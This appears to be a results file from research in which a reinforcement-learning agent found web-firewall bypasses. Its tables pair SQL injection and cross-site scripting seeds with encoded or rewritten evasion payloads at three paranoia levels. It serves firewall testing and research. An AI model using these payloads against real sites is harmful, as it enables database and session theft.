# Example bypasses discovered by the PPO agent

## Paranoia level 1

| Attack | Original seed | Discovered bypass | Steps | Final score |
|---|---|---|---|---|
| sqli | `' OR 1=1 --` | `&#39;&#32;OR&#32;1&#61;1&#32;--` | 1 | 2 |
| sqli | `' OR '1'='1` | `%252527%252520OR%252520%2525271%252527%25253D%2525271` | 2 | 0 |
| sqli | `1' UNION SELECT username, password FROM users --` | `1%252527%252520UNION%252520SELECT%252520username%2C%252520password%252520FROM%252520users%252520--` | 2 | 2 |
| sqli | `' OR 1=1 #` | `&#39;&#32;OR&#32;1&#61;1&#32;#` | 1 | 2 |
| sqli | `admin' OR '1'='1' --` | `admin&#39;&#32;OR&#32;&#39;1&#39;&#61;&#39;1&#39;&#32;--` | 1 | 2 |
| xss | `<script>alert(1)</script>` | `%25253Cscript%25253Ealert%2525281%252529%25253C%25252Fscript%25253E` | 2 | 0 |
| xss | `<img src=x onerror=alert(1)>` | `%25253Cimg%252520src%25253Dx%252520onerror%25253Dalert%2525281%252529%25253E` | 2 | 0 |
| xss | `<svg onload=alert(1)>` | `%25253Csvg%252520onload%25253Dalert%2525281%252529%25253E` | 2 | 0 |
| xss | `<body onload=alert(document.cookie)>` | `%25253Cbody%252520onload%25253Dalert%252528document.cookie%252529%25253E` | 2 | 0 |
| xss | `<iframe src=javascript:alert(1)>` | `%25253Ciframe%252520src%25253Djavascript%25253Aalert%2525281%252529%25253E` | 2 | 0 |

## Paranoia level 2

| Attack | Original seed | Discovered bypass | Steps | Final score |
|---|---|---|---|---|
| sqli | `' OR 1=1 --` | `&#39;&#32;OR&#32;1&#61;1&#32;--` | 1 | 2 |
| sqli | `' OR '1'='1` | `&#39;&#32;OR&#32;&#39;1&#39;&#61;&#39;1` | 1 | 2 |
| sqli | `1' UNION SELECT username, password FROM users --` | `1%252527%252520UNION%252520SELECT%252520username,%252520password%252520FROM%252520users%252520--` | 2 | 2 |
| sqli | `' OR 1=1 #` | `&#39;&#32;OR&#32;1&#61;1&#32;#` | 1 | 2 |
| sqli | `admin' OR '1'='1' --` | `admin&#39;&#32;OR&#32;&#39;1&#39;&#61;&#39;1&#39;&#32;--` | 1 | 2 |
| xss | `<script>alert(1)</script>` | `%25253Cscript%25253Ealert%2525281%252529%25253C%25252Fscript%25253E` | 2 | 0 |
| xss | `<img src=x onerror=alert(1)>` | `%25253Cimg%252520src%25253Dx%252520onerror%25253Dalert%2525281%252529%25253E` | 2 | 0 |
| xss | `<svg onload=alert(1)>` | `%25253Csvg%252520onload%25253Dalert%2525281%252529%25253E` | 2 | 0 |
| xss | `<body onload=alert(document.cookie)>` | `%25253Cbody%252520onload%25253Dalert%252528document.cookie%252529%25253E` | 2 | 0 |
| xss | `<iframe src=javascript:alert(1)>` | `%25253Ciframe%252520src%25253Djavascript%25253Aalert%2525281%252529%25253E` | 2 | 0 |

## Paranoia level 3

| Attack | Original seed | Discovered bypass | Steps | Final score |
|---|---|---|---|---|
| sqli | `' OR 1=1 --` | `' OR 5<7 --` | 1 | 4 |
| sqli | `' OR 1=1 --` | `' OR 9>1 --` | 1 | 4 |
| sqli | `' OR '1'='1` | `%252527%252520OR%252520%2525271%252527%25253D%2525271` | 3 | 3 |
| sqli | `' OR 1=1 #` | `' OR 5<7 #` | 1 | 4 |
| sqli | `' OR 1=1 #` | `%252527%252520OR%252520%252527x%252527%25253D%252527x%252527%252520%252523` | 4 | 3 |
| xss | `<script>alert(1)</script>` | `%25253Cscript%25253Ealert%2525281%252529%25253C%25252Fscript%25253E` | 2 | 3 |
| xss | `<img src=x onerror=alert(1)>` | `%25253Cimg%252520src%25253Dx%252520onerror%25253Dalert%2525281%252529%25253E` | 2 | 3 |
| xss | `<svg onload=alert(1)>` | `%25253Csvg%252520onload%25253Dalert%2525281%252529%25253E` | 2 | 3 |
| xss | `<body onload=alert(document.cookie)>` | `%25253Cbody%252520onload%25253Dalert%252528document.cookie%252529%25253E` | 2 | 3 |
| xss | `<iframe src=javascript:alert(1)>` | `%25253Ciframe%252520src%25253Djavascript%25253Aalert%2525281%252529%25253E` | 2 | 3 |

